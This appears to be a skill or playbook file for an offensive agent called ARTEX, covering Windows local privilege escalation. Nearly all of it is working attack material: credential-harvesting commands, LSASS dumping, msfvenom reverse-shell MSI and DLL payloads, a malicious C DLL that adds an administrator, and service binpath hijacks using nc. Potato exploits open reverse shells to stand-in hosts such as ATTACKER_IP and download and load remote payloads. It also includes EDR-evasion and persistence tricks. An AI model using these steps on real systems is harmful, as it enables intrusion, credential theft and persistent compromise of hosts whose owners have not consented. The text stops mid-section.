---
name: windows-privesc
description: Windows privilege escalation — credential harvesting, service/DLL/COM hijacking, token impersonation, potato attacks (JuicyPotato/PrintSpoofer/GodPotato/RoguePotato), AlwaysInstallElevated, scheduled tasks, ACL/DACL abuse, integrity levels, named pipes, and winPEAS/PrivescCheck.
trigger: windows privesc, windows privilege escalation, winpeas, privesccheck, token impersonation, alwaysinstallelevated, service exploitation, unquoted service path, seimpersonate, sebackup, scheduled task exploit, windows escalation, pass the hash, windows credentials, dll hijacking, com hijacking, juicypotato, printspoofer, godpotato, roguepotato, potato attacks, integrity levels, named pipe, acl abuse, dacl abuse, windows lpe
---

# Windows Local Privilege Escalation

Best automated tool: [WinPEAS](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

## Environment fit

Every technique in this file executes **on the Windows target itself**, via a shell/session
already obtained there (an Impacket `wmiexec.py`/`psexec.py` session, RDP, a reverse shell, etc.)
— ARTEX's own container is Debian Linux with no PowerShell/.NET, so none of the `cmd`/PowerShell
commands, Potato binaries, Mimikatz, or compiled exploit tools below run inside ARTEX itself. The
container's role is staging (fetching winPEAS, a Potato binary, etc. via `curl`/`wget` and
transferring it to the target) and, separately, driving Impacket from the Linux side to get a
shell on the target in the first place.

**Recon feeds this file**: run `winPEAS.exe`/`PrivescCheck.ps1` first (staged and executed on the
reached target) to get a prioritized candidate list, then come here for the exact
exploitation steps for whatever it flagged. Don't skip straight to guessing a technique without
that enumeration step on an unfamiliar host.

**If the host is domain-joined** and the finding is AD-specific (cached domain creds, LAPS,
delegation, a DC-reachable service), hand off to `active-directory-attacks` instead of treating it
as pure local privesc.

---

## Quick Enumeration Checklist

### System Info
- [ ] `systeminfo` — OS version, hotfixes, architecture
- [ ] Search kernel exploits: watson, wesng, searchsploit
- [ ] Interesting env vars: `set` / `dir env:`
- [ ] PowerShell history for passwords
- [ ] `AlwaysInstallElevated` registry keys
- [ ] WSUS using plain HTTP (not HTTPS)

### Security Controls
- [ ] Audit settings and WEF log forwarding
- [ ] LAPS deployed?
- [ ] WDigest enabled (plain-text in LSASS)?
- [ ] LSA Protection / RunAsPPL?
- [ ] Credential Guard?
- [ ] Cached credentials count
- [ ] AV / EDR product running
- [ ] AppLocker / WDAC policies
- [ ] UAC level

### Identity & Privileges
- [ ] `whoami /all` — current user, groups, privileges
- [ ] Member of any privileged group (Backup Operators, Server Operators, etc.)
- [ ] Interesting tokens: SeImpersonate, SeAssignPrimaryToken, SeTcb, SeBackup, SeRestore, SeCreateToken, SeLoadDriver, SeTakeOwnership, SeDebug, SeManageVolume
- [ ] Other logged-in sessions: `qwinsta`

### Services
- [ ] Can you modify any service? (`accesschk`)
- [ ] Can you modify the binary a service executes?
- [ ] Can you modify service registry keys?
- [ ] Unquoted service paths?
- [ ] Service triggers that fire privileged services?

### Applications & Files
- [ ] Write permissions on installed app binaries or folders
- [ ] Startup applications writable?
- [ ] Vulnerable third-party drivers (`driverquery`)
- [ ] DLL hijacking opportunities in PATH folders?

### Windows Credentials
- [ ] Winlogon registry (AutoLogon credentials)
- [ ] Windows Vault / cmdkey stored credentials
- [ ] DPAPI master keys accessible?
- [ ] Saved WiFi passwords
- [ ] Saved RDP connections
- [ ] AppCmd.exe (IIS credentials)
- [ ] SAM & SYSTEM backups
- [ ] Cloud credentials (.aws, .azure, gcloud)
- [ ] Cached GPP passwords (cpassword in SYSVOL)
- [ ] IIS web.config connection strings
- [ ] Browser credential databases

### Miscellaneous
- [ ] Leaked handles from privileged processes
- [ ] Named pipe impersonation opportunities
- [ ] Local services listening only on localhost

---

## System Information & Version Exploits

```cmd
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
wmic qfe get Caption,Description,HotFixID,InstalledOn
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE%
```

```powershell
[System.Environment]::OSVersion.Version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid}
Get-Hotfix -description "Security update"
```

**Exploit Suggesters:**
- [Watson](https://github.com/rasta-mouse/Watson) — embedded in winPEAS
- [wesng](https://github.com/bitsadmin/wesng) — `python wes.py systeminfo.txt`
- [Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- Metasploit: `post/multi/recon/local_exploit_suggester`

**Exploit Repos:**
- https://github.com/SecWiki/windows-kernel-exploits
- https://github.com/abatchy17/WindowsExploits

---

## Security Controls Enumeration

### PowerShell Logging
```cmd
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

### WDigest (plain-text in LSASS if enabled)
```cmd
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```
Value of 1 = plain-text passwords in LSASS memory.

### LSA Protection (RunAsPPL)
```cmd
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```
If enabled, non-protected processes cannot read/inject into LSASS even with SeDebugPrivilege.

### Credential Guard
```cmd
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### Cached Credentials
```cmd
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

### Audit Settings
```cmd
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS
```cmd
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled
```

---

## Users, Groups & Sessions

```cmd
net users %username%
net users
net localgroup
net localgroup Administrators
whoami /all
qwinsta
klist sessions
```

```powershell
Get-LocalUser | ft Name,Enabled,LastLogon
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
Get-WmiObject -Class Win32_UserAccount
powershell -command "Get-Clipboard"
net accounts
```

---

## Credential Harvesting

### PowerShell History
```cmd
type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```
```powershell
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

### Winlogon AutoLogon Credentials
```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"
```

### Windows Vault / Credential Manager
```cmd
cmdkey /list
runas /savecred /user:WORKGROUP\Administrator "\\10.10.10.10\SHARE\evil.exe"
runas /savecred /user:admin cmd.exe
```
Also use: Mimikatz, LaZagne, VaultPasswordView, credentialfileview.

### Unattend.xml / Sysprep Files (Post-Deployment Secrets)
```
C:\Unattend.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\system32\sysprep.inf
C:\Windows\system32\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.xml
C:\Windows\System32\Sysprep\unattend.xml
```
Credentials are often base64-encoded. `dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul`

### SAM & SYSTEM Backups
```
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

### DPAPI
```powershell
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```
Decrypt with Mimikatz: `dpapi::masterkey`, `dpapi::cred`, `sekurlsa::dpapi`

### PowerShell Exported Credentials (PSCredential XML)
```powershell
$credential = Import-Clixml -Path 'C:\pass.xml'
$credential.GetNetworkCredential().username
$credential.GetNetworkCredential().password
```

### PuTTY Credentials
```cmd
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername"
reg query HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions\ /f "Proxy" /s
```

### SSH Keys in Registry
```cmd
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```
Decrypt with: https://github.com/ropnop/windows_sshagent_extract

### Cached GPP Passwords (Group Policy Preferences)
Search `C:\ProgramData\Microsoft\Group Policy\history` for: Groups.xml, Services.xml, Scheduledtasks.xml, DataSources.xml, Printers.xml, Drives.xml (look for `cpassword` field).
```bash
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### IIS / Web Config
```cmd
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config | findstr connectionString
```
```powershell
Get-Childitem -Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem -Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

### AppCmd.exe (IIS App Pool Credentials)
Requires Admin + High Integrity. Location: `%systemroot%\system32\inetsrv\appcmd.exe`
```powershell
# Use PowerUP's Get-ApplicationHost function to extract credentials
```

### Sticky Notes Database
`C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`

### WiFi Passwords
```cmd
netsh wlan show profile
netsh wlan show profile <SSID> key=clear
```

### Saved RDP Connections
```
HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\
HKCU\Software\Microsoft\Terminal Server Client\Servers\
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```
Decrypt .rdg files: `mimikatz dpapi::rdg`

### Cloud Credentials
```
.aws\credentials
AppData\Roaming\gcloud\credentials.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### VNC / Other Registry Credentials
```cmd
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
```

### Browser Credentials
Tools: `mimikatz dpapi::chrome`, SharpWeb, SharpChromium, SharpDPAPI
Locations: `%APPDATA%\...\Chrome\User Data\Default\Login Data`, Firefox `key4.db`, `places.sqlite`

### Generic Password Search
```cmd
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
```

### Credential Search Tools
- [LaZagne](https://github.com/AlessandroZ/LaZagne) — broad credential extraction
- [SessionGopher](https://github.com/Arvanaghi/SessionGopher) — PuTTY, WinSCP, FileZilla, RDP sessions
  ```powershell
  Import-Module path\to\SessionGopher.ps1
  Invoke-SessionGopher -Thorough
  ```

### Memory Password Mining
```cmd
procdump.exe -accepteula -ma <proc_name>
```
Then load dump in Mimikatz: `sekurlsa::minidump lsass.dmp` → `sekurlsa::logonpasswords`

---

## Scheduled Task Exploitation

```cmd
schtasks /query /tn vulntask /fo list /v
schtasks /run /tn <taskname>
icacls <binary_path>
```

Look for tasks running as SYSTEM where:
- The binary is world-writable
- The binary folder is writable (DLL hijack)
- The task is configured to run a missing binary

```powershell
Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }
```

Monitor command lines for credentials passed at runtime:
```powershell
while($true) {
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

---

## AlwaysInstallElevated

BOTH registry keys must be 0x1 for exploitation:
```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### Exploitation

**msfvenom:**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f msi -o malicious.msi
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi
msiexec /quiet /qn /i C:\Windows\Temp\malicious.msi
```

**PowerUP:**
```powershell
Write-UserAddMSI
```

**Metasploit module:** `exploit/windows/local/always_install_elevated`

**Visual Studio MSI:** Create Setup Wizard project, add beacon.exe, set TargetPlatform x64, add Custom Action on Install pointing to payload, set Run64Bit=True.

---

## Service Exploitation

### Enumerate Services
```cmd
net start
wmic service list brief
sc query
Get-Service
```

### Check Service Permissions
```cmd
sc qc <servicename>
accesschk.exe /accepteula -qlc <servicename>
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
```

Dangerous permission levels: `SERVICE_ALL_ACCESS`, `SERVICE_CHANGE_CONFIG`, `WRITE_DAC`, `WRITE_OWNER`, `GENERIC_WRITE`, `GENERIC_ALL`

### Modify Service Binary Path
```cmd
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <servicename> binpath= "C:\Users\user\revshell.exe" obj= LocalSystem
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

### Insecure Service Binary Permissions
```cmd
# Find writable service binaries (not in system32)
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt
for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\""

icacls <binary_path>
icacls <path> /grant Everyone:F
sc stop <service> && sc start <service>
```

### Unquoted Service Paths
If a path contains spaces and is unquoted, Windows tries each space-delimited prefix as an executable:
```
C:\Program Files\App Name\service.exe
→ tries: C:\Program.exe → C:\Program Files\App.exe → C:\Program Files\App Name\service.exe
```

```cmd
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'
```
```powershell
Get-ServiceUnquoted -Verbose  # PowerUp
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

Metasploit: `exploit/windows/local/trusted_service_path`
```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### Service Registry Permissions
```cmd
reg query hklm\System\CurrentControlSet\Services /s /v imagepath
get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
# Change service image path via registry
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

Check `Authenticated Users` or `NT AUTHORITY\INTERACTIVE` for FullControl — if present, you can redirect service binary execution.

### Service Recovery Actions
If a service binary is replaceable and recovery is configured to run a binary on failure, privilege escalation may be possible.

### Registry Symlink Race — ATConfig (RegPwn / CVE-2026-24291)
Abuses Windows Accessibility feature copying HKCU ATConfig → HKLM session key. Win the race with an oplock, redirect the write to any HKLM value (e.g., service ImagePath):

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
net start msiserver
```

---

## Privileges & Token Impersonation

### Enumerate Privileges
```cmd
whoami /priv
```
Disabled tokens can usually be enabled. Use `EnableAllTokenPrivs.ps1` to enable all disabled tokens.

```powershell
.\EnableAllTokenPrivs.ps1
whoami /priv
```

### Token Privilege Reference

| Privilege | Impact | Exploitation Path |
|-----------|--------|-------------------|
| `SeImpersonatePrivilege` | SYSTEM | Potato family, RogueWinRM, named pipe impersonation |
| `SeAssignPrimaryTokenPrivilege` | SYSTEM | Potato family, CreateProcessAsUser |
| `SeTcbPrivilege` | SYSTEM | KERB_S4U_LOGON, arbitrary group injection |
| `SeBackupPrivilege` | Threat | Read any file: SAM/SYSTEM/NTDS.dit via `robocopy /b` or VSS |
| `SeRestorePrivilege` | SYSTEM | Write any file: replace binaries, DLL hijack, Image File Execution Options |
| `SeCreateTokenPrivilege` | SYSTEM | Create arbitrary token with NtCreateToken |
| `SeLoadDriverPrivilege` | SYSTEM | BYOVD — load vulnerable kernel driver, disable protections |
| `SeTakeOwnershipPrivilege` | SYSTEM | Take ownership of any object, replace system binaries |
| `SeDebugPrivilege` | SYSTEM | Dump/inject into non-PPL SYSTEM processes, duplicate tokens |
| `SeManageVolumePrivilege` | Threat | Raw volume read bypassing NTFS ACLs; exfil SAM/NTDS/CA keys |

Full reference: https://github.com/gtworek/Priv2Admin

### SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege
Allows impersonating any token you can get a handle to. Held by IIS APPPOOL, MSSQL, scheduled task service accounts.

**If the token is filtered** (LOCAL SERVICE / NETWORK SERVICE context with missing privileges), recover the full privilege set first:
```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
```
Then run the Potato family.

See Potato Attacks section below.

### SeBackupPrivilege — Dump SAM/SYSTEM/NTDS
```cmd
reg save hklm\system C:\Users\user\system.hive
reg save hklm\sam C:\Users\user\sam.hive
```
```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
```

VSS + robocopy (more reliable for locked files):
```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

### SeRestorePrivilege — Replace System Binaries
```powershell
.\Enable-SeRestorePrivilege.ps1
Rename-Item $env:WINDIR\System32\utilman.exe utilman.old
Copy-Item $env:WINDIR\System32\cmd.exe utilman.exe
# Lock console → Win+U → SYSTEM shell
```

### SeTakeOwnershipPrivilege — File Ownership
```cmd
takeown /f C:\some\file.txt
icacls C:\some\file.txt /grant <username>:F
```
Effective targets: `utilman.exe`, `%WINDIR%\repair\sam`, `%WINDIR%\repair\system`

### SeDebugPrivilege — LSASS Dump / Token Duplication
```
mimikatz.exe
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```
Note: If LSA Protection (RunAsPPL) is enabled, steal a token from a non-PPL SYSTEM process instead.

```powershell
import-module psgetsys.ps1
[MyProcess]::CreateProcessFromParent(<system_pid>, <command_to_execute>)
```

### SeLoadDriverPrivilege — BYOVD
```python
import winreg as reg
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName'
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```
Note: Microsoft vulnerable driver blocklist and HVCI increasingly block older public chains. Hunt for attacker-writable keys inside trusted system hives.

### SeManageVolumePrivilege — Raw Volume Read
Open `\\.\C:` for direct disk I/O bypassing NTFS ACLs. Particularly impactful on CA servers (exfiltrate CA private key → Golden Certificate).

### Pass-the-Hash
```bash
impacket-psexec -hashes <LMHASH>:<NTHASH> administrator@<target>
```

---

## Potato Attacks (SeImpersonate → SYSTEM)

All Potato variants require **SeImpersonatePrivilege** or **SeAssignPrimaryTokenPrivilege**. Typical contexts: IIS APPPOOL, MSSQL service accounts, scheduled tasks.

Quick check:
```cmd
whoami /priv | findstr /i impersonate
```

### Compatibility Matrix

| Tool | Win 10/11 | Server 2019/2022 | Notes |
|------|-----------|-----------------|-------|
| JuicyPotato | No | No | Legacy — dead on 1809+ |
| PrintSpoofer | Yes | Yes | Requires Print Spooler service |
| RoguePotato | Yes | Yes | Requires OXID resolver on TCP/135 |
| GodPotato | Yes | Yes | Best general-purpose modern choice |
| SigmaPotato | Yes | Yes | GodPotato fork, in-memory/.NET reflection |
| EfsPotato/SharpEfsPotato | Yes | Yes | MS-EFSR; try alt pipes if blocked |
| PrintNotifyPotato | Yes | Yes | Works even when Spooler is disabled |
| DCOMPotato | Yes | Yes | Two DCOM variants |
| DeadPotato | Yes | Yes | GodPotato + post-ex modules (noisy) |

### PrintSpoofer
```bash
PrintSpoofer.exe -c "nc.exe 10.10.10.10 443 -e cmd"
PrintSpoofer.exe -i   # interactive in current console
```
Requires: Print Spooler service running. Fails if Spooler disabled (post-PrintNightmare hardening).

### RoguePotato
```bash
RoguePotato.exe -r 10.10.10.10 -c "nc.exe 10.10.10.10 443 -e cmd" -l 9999
```
If outbound TCP/135 is blocked, pivot via socat:
```bash
# Redirector
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999
# Victim
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### GodPotato (recommended default)
```bash
GodPotato -cmd "cmd /c whoami"
GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```
Match binary to installed .NET runtime (e.g., `GodPotato-NET4.exe` for Server 2022). Staging from IIS webroot:
```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### SigmaPotato (GodPotato fork — in-memory execution)
```powershell
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```
Built-in `--revshell` flag. Separate `SigmaPotatoCore.exe` compiled against .NET 2.0 for PS Core.

### EfsPotato / SharpEfsPotato (MS-EFSR)
```bash
EfsPotato.exe "whoami"
# If one pipe fails, try alternatives:
EfsPotato <cmd> [pipe]  # pipe: lsarpc|efsrpc|samr|lsass|netlogon

SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
```
Error 0x6d3 = RPC auth failure — try a different pipe.

### PrintNotifyPotato (works when Spooler is disabled)
```cmd
PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
PrintNotifyPotato.exe whoami
```
Abuses PrintNotify COM service. No named-pipe listeners or external redirectors required.

### DCOMPotato
```cmd
PrinterNotifyPotato.exe "cmd /c whoami"
McpManagementPotato.exe "cmd /c whoami"
```

### DeadPotato (GodPotato + post-ex modules — noisy)
```cmd
DeadPotato.exe -rev 10.10.14.7:4444
DeadPotato.exe -newadmin pwned:P@ssw0rd!
DeadPotato.exe -cmd "cmd /c whoami"
DeadPotato.exe -mimi sam|lsa|all    # very noisy
DeadPotato.exe -sharphound
DeadPotato.exe -defender off        # very noisy
```
Use GodPotato/SigmaPotato when stealth matters.

### RogueWinRM (legacy SeImpersonate)
```cmd
RogueWinRM.exe -p "nc64.exe" -a "-e cmd.exe <ATTACKER_IP> <PORT>"
```
BITS service connects to port 5985 as SYSTEM — fake WinRM intercepts and impersonates.

---

## DLL Hijacking

### DLL Search Order (SafeDllSearchMode enabled, default)
1. Directory from which the application loaded
2. System directory (`C:\Windows\System32`)
3. 16-bit system directory (`C:\Windows\System`)
4. Windows directory (`C:\Windows`)
5. Current directory
6. PATH environment variable directories

SafeDllSearchMode disabled → current directory moves to position 2. Disable via: `HKLM\System\CurrentControlSet\Control\Session Manager\SafeDllSearchMode = 0`

**KnownDLLs** bypass the search entirely: `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`

### Finding Missing DLLs
Use **Procmon** (Sysinternals) with filters:
- `Result` is `NAME NOT FOUND`
- `Path` ends with `.dll`
- Optionally: `Process Name` contains `<target>`

### PATH DLL Hijack — Write Permissions Check
```cmd
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

PowerSploit functions: `Find-ProcessDLLHijack`, `Find-PathDLLHijack`, `Write-HijackDll`

### Common DLL Hijack Techniques

1. **DLL Replacement** — swap genuine DLL with malicious one; use DLL proxying to preserve functionality
2. **Search Order Hijacking** — place malicious DLL earlier in search path than legitimate copy
3. **Phantom DLL Hijacking** — create malicious DLL for a non-existent required DLL
4. **DLL Redirection** — modify `%PATH%`, `.exe.manifest`, or `.exe.local`
5. **WinSxS DLL Replacement** — substitute in WinSxS directory (DLL side-loading)
6. **Relative Path Hijacking** — plant DLL in user-controlled directory with copied app
7. **ZipSlip → Missing DLL** — craft malicious ZIP that drops DLL into app folder via path traversal

### Build Malicious DLLs

**msfvenom:**
```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.168.0.100 LPORT=4444 -f dll -o msf.dll
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
# For missing-DLL hijack:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=443 -f dll -o hostfxr.dll
```

**Minimal C DLL (x64):**
```c
// x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

**DLL Proxying** (preserve original functionality):
- [DLLirant](https://github.com/redteamsocietegenerale/DLLirant)
- [Spartacus](https://github.com/Accenture/Spartacus)

### Advanced: RTL_USER_PROCESS_PARAMETERS.DllPath
Force DLL search path for a newly created process via ntdll native APIs (`RtlCreateProcessParametersEx` + `RtlCreateUserProcess`), supplying an attacker-controlled `DllPath`. Any DLL imported by name (no absolute path, no safe loading flags) will resolve from your directory. Bypasses application directory restriction without colocating DLL with target EXE.

### .NET AppDomainManager Hijacking via `.exe.config`
For managed .NET Framework executables, the CLR reads an adjacent `<exe>.config` file. Placing `<appDomainManagerAssembly>` and `<appDomainManagerType>` elements gives pre-`Main()` execution inside the trusted process:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
</configuration>
```

`<etwEnable enabled="false"/>` disables CLR ETW from config rather than patching in memory — useful for EDR evasion.

Triage: `sigcheck -m target.exe` or `corflags target.exe` to confirm managed binary.

### Scheduled Task Rewrite for DLL Sideload Persistence
Rather than creating a new task (which defenders watch for), rewrite an existing vendor updater task's action to point to your trusted host EXE in a user-writable staging directory:
```cmd
schtasks /query /tn "<VendorTaskName>" /xml > task.xml
:: Edit <Exec><Command> and <Arguments> in task.xml
schtasks /create /tn "<VendorTaskName>" /xml task.xml /f
```

### Case Study: CVE-2025-1729 (Lenovo TPQMAssistant)
- `C:\ProgramData\Lenovo\TPQM\Assistant\` is writable by CREATOR OWNER
- Scheduled task runs `TPQMAssistant.exe` daily as logged-on user
- Binary probes local directory for `hostfxr.dll` (NAME NOT FOUND)
- Drop malicious `hostfxr.dll`, wait for scheduled task → code execution in user's context

### Case Study: Narrator OneCore TTS Localization DLL Hijack
Narrator probes: `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll`

Persistence trigger (SYSTEM on secure desktop):
```cmd
reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f
```
Press CTRL+WIN+ENTER at logon screen to trigger SYSTEM execution. Writing to System32 requires admin rights.

---

## COM Hijacking

**COM** components are identified via CLSID in: `HKEY_CLASSES_ROOT\CLSID` (merged from HKLM + HKCU).

The `InProcServer32` subkey points to the DLL. If you can overwrite the DLL, or add a HKCU-level CLSID entry (takes precedence over HKLM), you can redirect COM loading to your malicious DLL.

```cmd
reg query HKCU\Software\Classes\CLSID
```

Common persistence/escalation mechanism: add per-user CLSID entry under HKCU that shadows HKLM and points to malicious DLL — no admin required for HKCU write.

---

## ACL / DACL Abuse

### Enumerate Weak Folder Permissions
```cmd
accesschk.exe /accepteula
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*

icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
```

```powershell
